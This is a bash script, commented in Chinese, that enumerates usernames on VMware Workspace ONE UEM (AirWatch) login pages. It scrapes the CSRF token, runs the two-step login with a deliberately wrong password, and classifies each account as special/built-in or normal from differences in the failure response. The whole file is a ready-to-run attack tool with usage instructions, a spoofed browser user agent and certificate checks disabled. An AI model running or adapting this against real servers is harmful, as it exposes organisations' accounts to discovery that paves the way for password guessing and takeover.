#!/usr/bin/env bash
# Workspace ONE UEM (AirWatch) /AirWatch/Login/Login/Login-User 两步式登录
# 密码失败分支差异 → 用户名存在性/特殊账号枚举
# 用法: bash airwatch_login_user_enum.sh https://<host> <username>
set -u
HOST="${1:?usage: $0 https://<host> <username>}"
USERNAME="${2:?usage: $0 https://<host> <username>}"
PASS="${PASS:-WrongPass!x1}"
JAR="$(mktemp)"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CURL=(curl -sk --path-as-is --noproxy '*' -A "$UA")

# --- Step 1: 取登录页 + CSRF token + 会话 cookie ---
PAGE="$("${CURL[@]}" -c "$JAR" -b "$JAR" "$HOST/AirWatch/Login")"
TOK="$(printf '%s' "$PAGE" | grep -o 'name="__RequestVerificationToken"[^>]*value="[^"]*"' | head -1 | sed 's/.*value="\([^"]*\)".*/\1/')"
[ -z "$TOK" ] && { echo "NO_TOKEN  (登录页结构变化/被拦截)"; rm -f "$JAR"; exit 2; }

# --- Step 2: 只提交用户名，切到密码框（此步不区分用户） ---
R1="$("${CURL[@]}" -c "$JAR" -b "$JAR" -X POST \
  "$HOST/AirWatch/Login/Login/Login-User" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "ReturnUrl=/AirWatch/" \
  --data-urlencode "Hash=" \
  --data-urlencode "IsPasswordFieldVisible=False" \
  --data-urlencode "__RequestVerificationToken=$TOK" \
  --data-urlencode "UserName=$USERNAME" \
  --data-urlencode "RememberUsername=false" \
  --data-urlencode "Login=Next")"
TOK2="$(printf '%s' "$R1" | grep -o 'name=\\*"__RequestVerificationToken\\*"[^,]*value=\\*"[^"\\]*' | head -1 | sed 's/.*value=\\*"\([^"\\]*\).*/\1/')"
[ -z "$TOK2" ] && TOK2="$TOK"
sleep 1

# --- Step 3: 提交错误密码，观察失败分支 ---
BODY="$("${CURL[@]}" -c "$JAR" -b "$JAR" -X POST \
  "$HOST/AirWatch/Login/Login/Login-User" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "ReturnUrl=/AirWatch/" \
  --data-urlencode "Hash=" \
  --data-urlencode "IsPasswordFieldVisible=True" \
  --data-urlencode "__RequestVerificationToken=$TOK2" \
  --data-urlencode "UserName=$USERNAME" \
  --data-urlencode "Password=$PASS" \
  --data-urlencode "RememberUsername=false" \
  --data-urlencode "Login=Log In" \
  -w '\n__HTTP__%{http_code}' )"
CODE="$(printf '%s' "$BODY" | sed -n 's/.*__HTTP__//p')"
LEN="$(printf '%s' "$BODY" | sed 's/__HTTP__[0-9]*$//' | wc -c)"

if printf '%s' "$BODY" | grep -q '/AirWatch/Login/LoginFailed'; then
  VERDICT="SPECIAL_BRANCH (464B 类，特殊/内置账号)"
elif printf '%s' "$BODY" | grep -q 'Invalid credentials'; then
  VERDICT="NORMAL_BRANCH (约9.7KB，普通分支)"
else
  VERDICT="UNKNOWN (被拦截/版本变化/流程没走完)"
fi

printf '%-32s HTTP=%s  len=%s  =>  %s\n' "$USERNAME" "${CODE:-?}" "$LEN" "$VERDICT"
rm -f "$JAR"